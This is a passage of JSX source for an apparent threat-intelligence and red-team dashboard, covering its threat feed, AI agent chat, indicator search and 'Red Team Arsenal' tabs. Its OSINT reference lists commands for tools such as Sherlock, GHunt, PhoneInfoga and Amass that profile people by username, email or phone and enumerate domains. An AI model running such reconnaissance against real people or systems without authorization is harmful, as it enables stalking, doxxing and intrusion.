                <SectionTitle icon="🌐" title="GLOBAL THREAT MAP" sub="Live network activity · Malicious traffic flows" right={<span style={{ color: "#444", fontSize: 10, fontFamily: "monospace" }}>{Math.floor(Math.random() * 300 + 700)} nodes active</span>} />
                <NetworkCanvas />
                <div style={{ display: "flex", gap: 10, marginTop: 10 }}>
                  {[["#00d4ff","OSINT"],["#ef4444","MALWARE"],["#a855f7","APT"],["#10b981","SENSOR"],["#f59e0b","VULN"]].map(([c,l]) => (
                    <span key={l} style={{ fontSize: 10, color: c, fontFamily: "monospace", display: "flex", alignItems: "center", gap: 4 }}>
                      <span style={{ width: 6, height: 6, borderRadius: "50%", background: c, display: "inline-block" }} />{l}
                    </span>
                  ))}
                </div>
              </Panel>
              <Panel>
                <SectionTitle icon="⚡" title="LIVE THREAT FEED" sub="Real-time intelligence stream" color="#ef4444"
                  right={<span style={{ color: "#ef4444", fontSize: 10, fontFamily: "monospace", display: "flex", alignItems: "center", gap: 5 }}><Pulse /> STREAMING</span>} />
                <div style={{ maxHeight: 270, overflowY: "auto" }}>
                  {THREAT_EVENTS.map((e, i) => {
                    const sevC = { critical: "#a855f7", high: "#ef4444", medium: "#f59e0b", low: "#10b981" };
                    const typeC = { APT: "#ff0080", CVE: "#ef4444", MALWARE: "#a855f7", SCAN: "#06b6d4", PHISH: "#ec4899", DATA: "#f59e0b", BOT: "#10b981", VULN: "#ef4444", DDOS: "#f97316", CRED: "#ff6b35" };
                    return (
                      <div key={i} style={{ display: "flex", gap: 8, padding: "6px 0", borderBottom: "1px solid rgba(255,255,255,.03)", alignItems: "flex-start" }}>
                        <span style={{ color: "#333", fontSize: 10, whiteSpace: "nowrap", fontFamily: "monospace" }}>{e.time}</span>
                        <span style={{ background: `${typeC[e.type]}18`, border: `1px solid ${typeC[e.type]}44`, color: typeC[e.type], borderRadius: 3, padding: "1px 6px", fontSize: 9, fontWeight: 700, whiteSpace: "nowrap", fontFamily: "monospace" }}>{e.type}</span>
                        <span style={{ color: sevC[e.sev], fontSize: 11, fontFamily: "monospace", lineHeight: 1.5 }}>{e.msg}</span>
                      </div>
                    );
                  })}
                </div>
              </Panel>
            </div>

            {/* Agents Overview */}
            <Panel>
              <SectionTitle icon="🤖" title="AGENT ROSTER" sub="Click a card to open AI Chat with that agent" />
              <div style={{ display: "grid", gridTemplateColumns: "repeat(5,1fr)", gap: 10 }}>
                {Object.values(AGENTS).filter(a => a.id !== "auto").map(a => (
                  <div key={a.id} onClick={() => { setSelectedAgent(a.id); setAutoSelect(false); setTab("chat"); }}
                    style={{ background: "rgba(0,0,0,.4)", border: `1px solid ${a.color}33`, borderRadius: 8, padding: "12px 14px", cursor: "pointer", transition: "border .15s" }}>
                    <div style={{ fontSize: 22, marginBottom: 6 }}>{a.icon}</div>
                    <div style={{ color: a.color, fontFamily: "monospace", fontSize: 11, fontWeight: 700 }}>{a.name}</div>
                    <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace", marginTop: 4, lineHeight: 1.4 }}>{a.desc.substring(0, 55)}...</div>
                    <div style={{ marginTop: 8, display: "flex", flexWrap: "wrap", gap: 4 }}>
                      {(a.permissions || []).slice(0, 2).map(p => (
                        <span key={p} style={{ background: `${a.color}11`, border: `1px solid ${a.color}22`, color: a.color, borderRadius: 3, padding: "1px 5px", fontSize: 9, fontFamily: "monospace" }}>{p}</span>
                      ))}
                    </div>
                  </div>
                ))}
              </div>
            </Panel>
          </div>
        )}

        {/* ════════════════════ AI CHAT ════════════════════ */}
        {tab === "chat" && (
          <div style={{ display: "grid", gridTemplateColumns: "260px 1fr", gap: 14, height: "calc(100vh - 100px)" }}>
            {/* Sidebar: Agent + Model selection */}
            <div style={{ display: "flex", flexDirection: "column", gap: 10, overflowY: "auto" }}>
              <Panel style={{ padding: 12 }}>
                <div style={{ color: "#00d4ff", fontFamily: "monospace", fontSize: 11, fontWeight: 700, marginBottom: 10 }}>🧠 AGENT SELECTION</div>
                <label style={{ display: "flex", alignItems: "center", gap: 8, cursor: "pointer", marginBottom: 8 }}>
                  <input type="checkbox" checked={autoSelect} onChange={e => setAutoSelect(e.target.checked)}
                    style={{ accentColor: "#00ff88" }} />
                  <span style={{ color: autoSelect ? "#00ff88" : "#555", fontSize: 11, fontFamily: "monospace" }}>AUTO SELECT (recommended)</span>
                </label>
                {Object.values(AGENTS).map(a => (
                  <div key={a.id} onClick={() => { setSelectedAgent(a.id); if (a.id !== "auto") setAutoSelect(false); }}
                    className="nx-tool-cat"
                    style={{ display: "flex", alignItems: "center", gap: 8, padding: "7px 9px", borderRadius: 6, cursor: "pointer", transition: "all .1s", background: selectedAgent === a.id && !autoSelect ? `${a.color}14` : "transparent", border: `1px solid ${selectedAgent === a.id && !autoSelect ? a.color + "44" : "transparent"}`, marginBottom: 3 }}>
                    <span style={{ fontSize: 14 }}>{a.icon}</span>
                    <div>
                      <div style={{ color: selectedAgent === a.id && !autoSelect ? a.color : "#888", fontFamily: "monospace", fontSize: 10, fontWeight: 700 }}>{a.name}</div>
                    </div>
                  </div>
                ))}
              </Panel>

              <Panel style={{ padding: 12 }}>
                <div style={{ color: "#f59e0b", fontFamily: "monospace", fontSize: 11, fontWeight: 700, marginBottom: 10 }}>🔀 AI PROVIDER</div>
                {Object.entries(AI_PROVIDERS).map(([pid, prov]) => {
                  const hasKey = pid === "anthropic" || !!apiKeys[pid]?.trim();
                  return (
                    <div key={pid} onClick={() => { if (hasKey) { setSelectedProvider(pid); setSelectedModel(prov.models[0].id); setAutoSelect(false); } }}
                      style={{ padding: "7px 9px", borderRadius: 6, marginBottom: 4, cursor: hasKey ? "pointer" : "not-allowed", background: selectedProvider === pid && !autoSelect ? `${prov.color}14` : "rgba(255,255,255,.02)", border: `1px solid ${selectedProvider === pid && !autoSelect ? prov.color + "44" : "rgba(255,255,255,.06)"}`, opacity: hasKey ? 1 : .4 }}>
                      <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center" }}>
                        <span style={{ color: prov.color, fontFamily: "monospace", fontSize: 11, fontWeight: 700 }}>{prov.icon} {prov.name}</span>
                        <span style={{ fontSize: 9, color: hasKey ? "#10b981" : "#555", fontFamily: "monospace" }}>{hasKey ? "●" : "○"} {prov.free ? "FREE" : "PAID"}</span>
                      </div>
                      {prov.needsKey && !hasKey && <div style={{ color: "#555", fontSize: 9, fontFamily: "monospace", marginTop: 3 }}>→ Add key in ⚙️ Settings</div>}
                    </div>
                  );
                })}
              </Panel>

              {!autoSelect && selectedProvider && (
                <Panel style={{ padding: 12 }}>
                  <div style={{ color: "#a855f7", fontFamily: "monospace", fontSize: 11, fontWeight: 700, marginBottom: 8 }}>⚙️ MODEL</div>
                  <select value={selectedModel} onChange={e => setSelectedModel(e.target.value)} style={{ width: "100%", background: "rgba(0,0,0,.5)", border: "1px solid rgba(255,255,255,.1)", borderRadius: 6, padding: "7px 10px", color: "#ccc", fontFamily: "monospace", fontSize: 11 }}>
                    {(AI_PROVIDERS[selectedProvider]?.models || []).map(m => (
                      <option key={m.id} value={m.id}>{m.name} ({m.ctx})</option>
                    ))}
                  </select>
                </Panel>
              )}
            </div>

            {/* Chat Area */}
            <Panel style={{ display: "flex", flexDirection: "column", padding: 0, overflow: "hidden" }}>
              {/* Chat header */}
              <div style={{ borderBottom: "1px solid rgba(255,255,255,.07)", padding: "12px 18px", display: "flex", alignItems: "center", gap: 12 }}>
                {autoSelect ? (
                  <>
                    <span style={{ fontSize: 18 }}>🧠</span>
                    <div>
                      <div style={{ color: "#00ff88", fontFamily: "monospace", fontSize: 12, fontWeight: 700 }}>AUTO SELECT MODE</div>
                      <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace" }}>Melhor agente + modelo selecionado automaticamente</div>
                    </div>
                  </>
                ) : (
                  <>
                    <span style={{ fontSize: 18 }}>{AGENTS[selectedAgent]?.icon}</span>
                    <div>
                      <div style={{ color: AGENTS[selectedAgent]?.color, fontFamily: "monospace", fontSize: 12, fontWeight: 700 }}>{AGENTS[selectedAgent]?.name}</div>
                      <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace" }}>{AI_PROVIDERS[selectedProvider]?.name} · {selectedModel}</div>
                    </div>
                  </>
                )}
                {currentAgent && (
                  <div style={{ marginLeft: "auto", display: "flex", alignItems: "center", gap: 8, background: `${currentAgent.color}14`, border: `1px solid ${currentAgent.color}44`, borderRadius: 6, padding: "4px 12px" }}>
                    <Pulse color={currentAgent.color} />
                    <span style={{ color: currentAgent.color, fontSize: 10, fontFamily: "monospace" }}>{currentAgent.icon} {currentAgent.name} analyzing... [{currentAgent.resolvedProvider}/{currentAgent.resolvedModel.split("/").pop()}]</span>
                  </div>
                )}
                <button onClick={() => setChatHistory([{ role: "assistant", content: "🔴 NEXUS RESETADO. Pronto para nova sessão.", agent: "auto", provider: "anthropic", model: "claude-sonnet-4-20250514" }])}
                  style={{ marginLeft: "auto", background: "rgba(239,68,68,.08)", border: "1px solid rgba(239,68,68,.2)", color: "#ef444488", borderRadius: 5, padding: "4px 10px", cursor: "pointer", fontSize: 10, fontFamily: "monospace" }}>
                  CLEAR
                </button>
              </div>

              {/* Messages */}
              <div style={{ flex: 1, overflowY: "auto", padding: "16px 18px", display: "flex", flexDirection: "column", gap: 14 }}>
                {chatHistory.map((msg, i) => {
                  const isUser = msg.role === "user";
                  const agent = AGENTS[msg.agent] || AGENTS.auto;
                  return (
                    <div key={i} className="nx-msg" style={{ display: "flex", flexDirection: isUser ? "row-reverse" : "row", gap: 10, alignItems: "flex-start" }}>
                      <div style={{ width: 32, height: 32, borderRadius: "50%", background: isUser ? "rgba(0,212,255,.15)" : `${agent.color}18`, border: `1px solid ${isUser ? "#00d4ff33" : agent.color + "44"}`, display: "flex", alignItems: "center", justifyContent: "center", flexShrink: 0, fontSize: 14 }}>
                        {isUser ? "👤" : agent.icon}
                      </div>
                      <div style={{ maxWidth: "78%", background: isUser ? "rgba(0,212,255,.06)" : "rgba(0,0,0,.5)", border: `1px solid ${isUser ? "rgba(0,212,255,.15)" : "rgba(255,255,255,.06)"}`, borderRadius: isUser ? "10px 2px 10px 10px" : "2px 10px 10px 10px", padding: "10px 14px" }}>
                        {!isUser && msg.agent && (
                          <div style={{ display: "flex", gap: 6, marginBottom: 7, flexWrap: "wrap" }}>
                            <span style={{ color: agent.color, fontSize: 9, fontFamily: "monospace", fontWeight: 700 }}>{agent.name}</span>
                            <span style={{ color: "#333", fontSize: 9, fontFamily: "monospace" }}>·</span>
                            <span style={{ color: "#555", fontSize: 9, fontFamily: "monospace" }}>{AI_PROVIDERS[msg.provider]?.name}</span>
                            <span style={{ color: "#333", fontSize: 9, fontFamily: "monospace" }}>·</span>
                            <span style={{ color: "#444", fontSize: 9, fontFamily: "monospace" }}>{(msg.model || "").split("/").pop()}</span>
                          </div>
                        )}
                        <pre style={{ color: msg.error ? "#f59e0b" : isUser ? "#cdd6f4" : "#c8d3e8", fontFamily: "monospace", fontSize: 12, lineHeight: 1.65, margin: 0 }}>{msg.content}</pre>
                      </div>
                    </div>
                  );
                })}
                {chatLoading && (
                  <div style={{ display: "flex", gap: 10, alignItems: "center" }}>
                    <div style={{ width: 32, height: 32, borderRadius: "50%", background: "rgba(0,212,255,.1)", display: "flex", alignItems: "center", justifyContent: "center", fontSize: 14 }}>🧠</div>
                    <div style={{ display: "flex", gap: 4 }}>
                      {[0,1,2].map(d => <span key={d} style={{ width: 7, height: 7, borderRadius: "50%", background: "#00d4ff", animation: `nx-pulse 1.2s ${d * .2}s infinite` }} />)}
                    </div>
                  </div>
                )}
                <div ref={chatEndRef} />
              </div>

              {/* Input */}
              <div style={{ borderTop: "1px solid rgba(255,255,255,.06)", padding: "12px 16px", display: "flex", gap: 8 }}>
                <textarea
                  value={chatInput} onChange={e => setChatInput(e.target.value)}
                  onKeyDown={e => { if (e.key === "Enter" && !e.shiftKey) { e.preventDefault(); sendChat(); } }}
                  placeholder="Digite sua consulta de inteligência... (Enter para enviar, Shift+Enter para nova linha)"
                  rows={2}
                  style={{ flex: 1, background: "rgba(0,0,0,.5)", border: "1px solid rgba(0,212,255,.15)", borderRadius: 8, padding: "10px 14px", color: "#e2e8f0", fontFamily: "monospace", fontSize: 12, resize: "none" }}
                />
                <button onClick={sendChat} disabled={chatLoading || !chatInput.trim()} style={{ background: chatLoading ? "rgba(0,212,255,.06)" : "rgba(0,212,255,.12)", border: "1px solid #00d4ff", color: "#00d4ff", borderRadius: 8, padding: "0 20px", cursor: chatLoading ? "not-allowed" : "pointer", fontFamily: "monospace", fontWeight: 700, fontSize: 12, minWidth: 90 }}>
                  {chatLoading ? "..." : "SEND ▶"}
                </button>
              </div>
            </Panel>
          </div>
        )}

        {/* ════════════════════ INTEL SEARCH ════════════════════ */}
        {tab === "search" && (
          <div style={{ display: "flex", flexDirection: "column", gap: 16 }}>
            <Panel>
              <SectionTitle icon="🔎" title="NEXUS INTELLIGENCE SEARCH" sub="IP · Domain · Hash (MD5/SHA1/SHA256) · Email · URL · CVE · ASN · Username" />
              <div style={{ display: "flex", gap: 8, marginBottom: 8 }}>
                <div style={{ flex: 1, display: "flex", alignItems: "center", background: "rgba(0,0,0,.5)", border: "1px solid rgba(0,212,255,.18)", borderRadius: 9, padding: "4px 4px 4px 14px" }}>
                  <input value={searchQuery} onChange={e => setSearchQuery(e.target.value)} onKeyDown={e => e.key === "Enter" && runSearch()}
                    placeholder="Investigar: 185.220.101.47 · malware.domain.com · 44d88612fea8a8f36de82e · admin@corp.com · CVE-2024-3400 ..."
                    style={{ flex: 1, background: "transparent", border: "none", color: "#e2e8f0", fontFamily: "monospace", fontSize: 13, padding: "8px 4px" }} />
                  {searchQuery && (() => { const t = detectIndicatorType(searchQuery); return t ? <span style={{ background: `${t.color}18`, border: `1px solid ${t.color}44`, color: t.color, borderRadius: 4, padding: "2px 9px", fontSize: 10, fontFamily: "monospace", whiteSpace: "nowrap", marginRight: 6 }}>{t.icon} {t.type}</span> : null; })()}
                </div>
                <button onClick={runSearch} disabled={searchLoading} style={{ background: searchLoading ? "rgba(0,212,255,.06)" : "rgba(0,212,255,.12)", border: "1px solid #00d4ff", color: "#00d4ff", borderRadius: 9, padding: "0 28px", cursor: "pointer", fontFamily: "monospace", fontWeight: 700, fontSize: 13 }}>
                  {searchLoading ? "⟳ SCANNING..." : "INVESTIGATE"}
                </button>
              </div>
              <div style={{ display: "flex", gap: 8, flexWrap: "wrap" }}>
                {["185.220.101.47","malware-cdn.xyz","44d88612fea8a8f36de82e1361b2cef2","CVE-2024-3400","APT28","LockBit ransomware"].map(ex => (
                  <button key={ex} onClick={() => setSearchQuery(ex)} style={{ background: "rgba(255,255,255,.03)", border: "1px solid rgba(255,255,255,.08)", color: "#555", borderRadius: 5, padding: "3px 10px", cursor: "pointer", fontFamily: "monospace", fontSize: 10 }}>
                    {ex}
                  </button>
                ))}
              </div>
            </Panel>

            {searchResult && !searchResult.error && (
              <div style={{ display: "flex", flexDirection: "column", gap: 12 }}>
                <div style={{ display: "grid", gridTemplateColumns: "180px 1fr 1fr", gap: 12 }}>
                  {/* Risk Score */}
                  <Panel style={{ textAlign: "center" }}>
                    <div style={{ color: "#666", fontSize: 10, fontFamily: "monospace", marginBottom: 8 }}>RISK SCORE</div>
                    <div style={{ color: { low: "#10b981", medium: "#f59e0b", high: "#ef4444", critical: "#a855f7" }[searchResult.risk_level] || "#10b981", fontFamily: "'Orbitron',monospace", fontSize: 42, fontWeight: 900 }}>{searchResult.risk_score}</div>
                    <div style={{ marginTop: 8, height: 5, background: "rgba(255,255,255,.06)", borderRadius: 3 }}>
                      <div style={{ height: "100%", width: `${searchResult.risk_score}%`, background: { low: "#10b981", medium: "#f59e0b", high: "#ef4444", critical: "#a855f7" }[searchResult.risk_level], borderRadius: 3 }} />
                    </div>
                    <div style={{ marginTop: 8, display: "flex", flexWrap: "wrap", gap: 4, justifyContent: "center" }}>
                      {(searchResult.tags || []).map((t, i) => <span key={i} style={{ background: "rgba(255,255,255,.04)", borderRadius: 3, padding: "1px 6px", fontSize: 9, color: "#666", fontFamily: "monospace" }}>{t}</span>)}
                    </div>
                  </Panel>
                  {/* Summary */}
                  <Panel>
                    <div style={{ color: "#00d4ff", fontSize: 11, fontFamily: "monospace", fontWeight: 700, marginBottom: 8 }}>INTELLIGENCE SUMMARY</div>
                    <p style={{ color: "#cdd6f4", fontFamily: "monospace", fontSize: 12, lineHeight: 1.7, marginBottom: 10 }}>{searchResult.summary}</p>
                    {searchResult.asn && <div style={{ fontSize: 11, fontFamily: "monospace", color: "#888" }}>ASN: <span style={{ color: "#ccc" }}>{searchResult.asn}</span> · Country: <span style={{ color: "#ccc" }}>{searchResult.country}</span></div>}
                    {(searchResult.threat_actors || []).length > 0 && (
                      <div style={{ marginTop: 8 }}>
                        <span style={{ color: "#a855f7", fontSize: 11, fontFamily: "monospace" }}>THREAT ACTORS: </span>
                        {searchResult.threat_actors.map((a, i) => <span key={i} style={{ color: "#ef4444", fontSize: 11, fontFamily: "monospace", marginRight: 8 }}>{a}</span>)}
                      </div>
                    )}
                    {(searchResult.campaigns || []).length > 0 && (
                      <div style={{ marginTop: 6 }}>
                        <span style={{ color: "#f97316", fontSize: 11, fontFamily: "monospace" }}>CAMPAIGNS: </span>
                        {searchResult.campaigns.map((c, i) => <span key={i} style={{ color: "#f97316", fontSize: 11, fontFamily: "monospace", marginRight: 8 }}>{c}</span>)}
                      </div>
                    )}
                  </Panel>
                  {/* Findings */}
                  <Panel>
                    <div style={{ color: "#f59e0b", fontSize: 11, fontFamily: "monospace", fontWeight: 700, marginBottom: 8 }}>📊 FINDINGS</div>
                    {(searchResult.findings || []).map((f, i) => (
                      <div key={i} style={{ display: "flex", justifyContent: "space-between", padding: "5px 0", borderBottom: "1px solid rgba(255,255,255,.03)" }}>
                        <span style={{ color: "#666", fontFamily: "monospace", fontSize: 11 }}>{f.category}</span>
                        <span style={{ color: "#ccc", fontFamily: "monospace", fontSize: 11, maxWidth: "55%", textAlign: "right" }}>{f.value}</span>
                      </div>
                    ))}
                  </Panel>
                </div>
                <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr 1fr", gap: 12 }}>
                  <Panel>
                    <div style={{ color: "#ef4444", fontSize: 11, fontFamily: "monospace", fontWeight: 700, marginBottom: 8 }}>⚔️ MITRE ATT&CK</div>
                    {(searchResult.mitre_techniques || []).map((t, i) => (
                      <div key={i} style={{ padding: "4px 0", borderBottom: "1px solid rgba(255,255,255,.03)", color: "#cdd6f4", fontFamily: "monospace", fontSize: 11 }}>{t}</div>
                    ))}
                  </Panel>
                  <Panel>
                    <div style={{ color: "#10b981", fontSize: 11, fontFamily: "monospace", fontWeight: 700, marginBottom: 8 }}>🛡️ RECOMMENDATIONS</div>
                    {(searchResult.recommendations || []).map((r, i) => (
                      <div key={i} style={{ padding: "4px 0", color: "#888", fontFamily: "monospace", fontSize: 11 }}>• {r}</div>
                    ))}
                  </Panel>
                  <Panel>
                    <div style={{ color: "#06b6d4", fontSize: 11, fontFamily: "monospace", fontWeight: 700, marginBottom: 8 }}>🔍 DETECTION RULES</div>
                    {(searchResult.detection_rules || []).map((r, i) => (
                      <div key={i} style={{ padding: "4px 0", color: "#888", fontFamily: "monospace", fontSize: 11 }}>• {r}</div>
                    ))}
                  </Panel>
                </div>
                {(searchResult.related_iocs || []).length > 0 && (
                  <Panel>
                    <div style={{ color: "#ef4444", fontSize: 11, fontFamily: "monospace", fontWeight: 700, marginBottom: 10 }}>🔗 RELATED IOCs</div>
                    <div style={{ display: "flex", flexWrap: "wrap", gap: 8 }}>
                      {searchResult.related_iocs.map((ioc, i) => (
                        <span key={i} onClick={() => { setSearchQuery(ioc); }} style={{ background: "rgba(239,68,68,.08)", border: "1px solid rgba(239,68,68,.25)", borderRadius: 4, padding: "3px 10px", fontSize: 11, color: "#ef4444", fontFamily: "monospace", cursor: "pointer" }}>{ioc}</span>
                      ))}
                    </div>
                  </Panel>
                )}
              </div>
            )}
            {searchResult?.error && (
              <Panel><span style={{ color: "#f59e0b", fontFamily: "monospace", fontSize: 12 }}>⚠ {searchResult.error}</span></Panel>
            )}
          </div>
        )}

        {/* ════════════════════ RED TEAM ARSENAL ════════════════════ */}
        {tab === "arsenal" && (
          <div style={{ display: "flex", flexDirection: "column", gap: 12 }}>
            <div style={{ background: "rgba(239,68,68,.05)", border: "1px solid rgba(239,68,68,.2)", borderRadius: 8, padding: "10px 16px", display: "flex", gap: 10, alignItems: "flex-start" }}>
              <span style={{ fontSize: 18 }}>⚠️</span>
              <div style={{ color: "#888", fontSize: 11, fontFamily: "monospace" }}>
                <span style={{ color: "#ef4444", fontWeight: 700 }}>AUTHORIZED USE ONLY</span> — Estas ferramentas são para pentesters licenciados, red teamers e pesquisadores de segurança. Use somente em sistemas que você possui ou tem autorização escrita explícita. Acesso não autorizado é ilegal.
              </div>
            </div>
            <div style={{ display: "grid", gridTemplateColumns: "210px 1fr", gap: 14 }}>
              {/* Category list */}
              <div style={{ display: "flex", flexDirection: "column", gap: 3 }}>
                {Object.entries(ARSENAL).map(([cat, data]) => (
                  <div key={cat} className="nx-tool-cat" onClick={() => setArsenalCat(cat)}
                    style={{ display: "flex", alignItems: "center", gap: 8, padding: "8px 11px", borderRadius: 7, cursor: "pointer", transition: "all .1s", background: arsenalCat === cat ? `${data.color}12` : "rgba(255,255,255,.02)", border: `1px solid ${arsenalCat === cat ? data.color + "44" : "rgba(255,255,255,.05)"}` }}>
                    <span style={{ fontSize: 14 }}>{cat.split(" ")[0]}</span>
                    <div>
                      <div style={{ color: arsenalCat === cat ? data.color : "#666", fontFamily: "monospace", fontSize: 10, fontWeight: 700 }}>{cat.replace(/^\S+\s/, "")}</div>
                      <div style={{ color: "#333", fontFamily: "monospace", fontSize: 9 }}>{data.tools.length} tools</div>
                    </div>
                  </div>
                ))}
                <div style={{ marginTop: 8, padding: "8px 11px", background: "rgba(0,0,0,.3)", borderRadius: 7, border: "1px solid rgba(255,255,255,.04)" }}>
                  <div style={{ color: "#00d4ff", fontFamily: "monospace", fontSize: 10, fontWeight: 700 }}>TOTAL</div>
                  <div style={{ color: "#ccc", fontFamily: "'Orbitron',monospace", fontSize: 18, fontWeight: 900 }}>{totalTools}</div>
                  <div style={{ color: "#444", fontFamily: "monospace", fontSize: 9 }}>tools catalogued</div>
                </div>
              </div>
              {/* Tool list */}
              <Panel style={{ display: "flex", flexDirection: "column", gap: 12 }}>
                <div style={{ display: "flex", gap: 10, alignItems: "center" }}>
                  <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
                    <span style={{ fontSize: 22 }}>{arsenalCat.split(" ")[0]}</span>
                    <div>
                      <div className="nx-title" style={{ color: arcCat?.color, fontSize: 13, fontWeight: 700 }}>{arsenalCat.replace(/^\S+\s/, "")}</div>
                      <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace" }}>{filteredTools.length}/{arcCat?.tools.length} tools shown</div>
                    </div>
                  </div>
                  <div style={{ marginLeft: "auto", display: "flex", gap: 8 }}>
                    <input value={arsenalSearch} onChange={e => setArsenalSearch(e.target.value)} placeholder="filter..."
                      style={{ background: "rgba(0,0,0,.4)", border: "1px solid rgba(255,255,255,.09)", borderRadius: 6, padding: "6px 12px", color: "#ccc", fontFamily: "monospace", fontSize: 11, width: 160 }} />
                    <select value={arsenalRisk} onChange={e => setArsenalRisk(e.target.value)}
                      style={{ background: "rgba(0,0,0,.5)", border: "1px solid rgba(255,255,255,.09)", borderRadius: 6, padding: "6px 10px", color: "#ccc", fontFamily: "monospace", fontSize: 11 }}>
                      <option value="all">ALL RISK</option>
                      <option value="low">LOW</option>
                      <option value="medium">MEDIUM</option>
                      <option value="high">HIGH</option>
                      <option value="critical">CRITICAL</option>
                    </select>
                    <button onClick={() => { setSelectedAgent("redteam"); setAutoSelect(false); setChatInput(`Preciso de orientação sobre como usar ferramentas de ${arsenalCat.replace(/^\S+\s/, "")} em um pentest autorizado. Detalhe a metodologia.`); setTab("chat"); }}
                      style={{ background: "rgba(255,107,53,.1)", border: "1px solid rgba(255,107,53,.3)", color: "#ff6b35", borderRadius: 6, padding: "6px 14px", cursor: "pointer", fontFamily: "monospace", fontSize: 11 }}>
                      ⚔️ Ask AI
                    </button>
                  </div>
                </div>
                <div style={{ display: "flex", flexDirection: "column", gap: 7, overflowY: "auto", maxHeight: "calc(100vh - 260px)" }}>
                  {filteredTools.map((tool, i) => <ToolCard key={i} tool={tool} catColor={arcCat?.color} />)}
                  {filteredTools.length === 0 && <div style={{ color: "#333", fontFamily: "monospace", textAlign: "center", padding: 40 }}>No tools match filter</div>}
                </div>
              </Panel>
            </div>
          </div>
        )}

        {/* ════════════════════ INTEGRATIONS ════════════════════ */}
        {tab === "apis" && (
          <div style={{ display: "flex", flexDirection: "column", gap: 16 }}>
            <Panel>
              <SectionTitle icon="🔗" title="OSINT API INTEGRATIONS" sub="Public threat intelligence and OSINT APIs — all free tier available" />
              <div style={{ display: "grid", gridTemplateColumns: "repeat(4,1fr)", gap: 10 }}>
                {OSINT_APIS.map((api, i) => (
                  <a key={i} href={api.url} target="_blank" rel="noreferrer" style={{ textDecoration: "none" }}>
                    <div style={{ background: "rgba(0,0,0,.4)", border: `1px solid ${api.color}22`, borderRadius: 9, padding: "14px 16px", cursor: "pointer", transition: "border .2s" }}>
                      <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 8 }}>
                        <span style={{ fontSize: 22 }}>{api.icon}</span>
                        <span style={{ fontSize: 9, color: "#10b981", fontFamily: "monospace", background: "rgba(16,185,129,.1)", border: "1px solid rgba(16,185,129,.2)", borderRadius: 3, padding: "1px 7px" }}>FREE</span>
                      </div>
                      <div style={{ color: api.color, fontWeight: 700, fontSize: 12, fontFamily: "monospace" }}>{api.name}</div>
                      <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace", marginTop: 4 }}>{api.desc}</div>
                    </div>
                  </a>
                ))}
              </div>
            </Panel>

            <Panel>
              <SectionTitle icon="🤖" title="AI PROVIDERS STATUS" sub="Configure API keys in Settings → free providers need keys from their websites" color="#a855f7" />
              <div style={{ display: "grid", gridTemplateColumns: "repeat(2,1fr)", gap: 10 }}>
                {Object.entries(AI_PROVIDERS).map(([pid, prov]) => {
                  const hasKey = pid === "anthropic" || !!apiKeys[pid]?.trim();
                  return (
                    <div key={pid} style={{ background: "rgba(0,0,0,.4)", border: `1px solid ${prov.color}22`, borderRadius: 9, padding: "14px 16px" }}>
                      <div style={{ display: "flex", justifyContent: "space-between", alignItems: "flex-start", marginBottom: 10 }}>
                        <div>
                          <div style={{ color: prov.color, fontFamily: "monospace", fontSize: 13, fontWeight: 700 }}>{prov.icon} {prov.name}</div>
                          <div style={{ color: "#444", fontSize: 10, fontFamily: "monospace", marginTop: 3 }}>{prov.note || (prov.free ? "Free tier available" : "Paid API")}</div>
                        </div>
                        <span style={{ fontSize: 10, color: hasKey ? "#10b981" : "#555", fontFamily: "monospace", background: hasKey ? "rgba(16,185,129,.1)" : "rgba(255,255,255,.05)", border: `1px solid ${hasKey ? "rgba(16,185,129,.3)" : "rgba(255,255,255,.1)"}`, borderRadius: 4, padding: "2px 9px" }}>
                          {hasKey ? "● ACTIVE" : "○ NO KEY"}
                        </span>
                      </div>
                      <div style={{ display: "flex", flexWrap: "wrap", gap: 5 }}>
                        {prov.models.map(m => (
                          <span key={m.id} style={{ background: `${prov.color}0d`, border: `1px solid ${prov.color}22`, borderRadius: 4, padding: "2px 8px", fontSize: 9, color: prov.color, fontFamily: "monospace" }}>
                            {m.name} · {m.ctx}
                          </span>
                        ))}
                      </div>
                      {prov.needsKey && !hasKey && (
                        <a href={prov.keyUrl} target="_blank" rel="noreferrer" style={{ display: "inline-block", marginTop: 8, color: prov.color, fontSize: 10, fontFamily: "monospace" }}>
                          → Obter API key gratuita em {prov.keyUrl?.split("/")[2]}
                        </a>
                      )}
                    </div>
                  );
                })}
              </div>
            </Panel>

            <Panel>
              <SectionTitle icon="🛠️" title="OSINT TOOLS REFERENCE" sub="Ferramentas open-source para investigação — clique em Ask AI para orientação" color="#f97316" />
              <div style={{ display: "grid", gridTemplateColumns: "repeat(3,1fr)", gap: 10 }}>
                {[
                  { n:"Sherlock", d:"Username hunting 400+ networks", c:"python3 sherlock username", color:"#f59e0b" },
                  { n:"Maigret", d:"Person profiling by username", c:"python3 -m maigret username", color:"#a855f7" },
                  { n:"Holehe", d:"Email account checker 120+ sites", c:"holehe email@example.com", color:"#ec4899" },
                  { n:"GHunt", d:"Google account OSINT", c:"python3 ghunt.py email target@gmail.com", color:"#ef4444" },
                  { n:"SpiderFoot", d:"Automated OSINT aggregator", c:"python3 sf.py -l 0.0.0.0:5001", color:"#00d4ff" },
                  { n:"Phoneinfoga", d:"Phone number OSINT scanner", c:"phoneinfoga scan -n +5511999999999", color:"#10b981" },
                  { n:"Photon", d:"OSINT web crawler", c:"python3 photon.py -u http://target.com", color:"#f97316" },
                  { n:"Amass", d:"DNS enumeration & attack surface", c:"amass enum -d domain.com -active", color:"#06b6d4" },
                  { n:"TruffleHog", d:"Secrets in git repositories", c:"trufflehog git https://github.com/org/repo", color:"#84cc16" },
                ].map((t, i) => (
                  <div key={i} style={{ background: "rgba(0,0,0,.4)", border: `1px solid ${t.color}22`, borderRadius: 8, padding: "12px 14px" }}>
                    <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 4 }}>
                      <span style={{ color: t.color, fontFamily: "monospace", fontWeight: 700, fontSize: 12 }}>{t.n}</span>
                      <button onClick={() => { setSelectedAgent("osint"); setAutoSelect(false); setChatInput(`Como usar ${t.n} efetivamente para OSINT? Dê exemplos práticos.`); setTab("chat"); }}
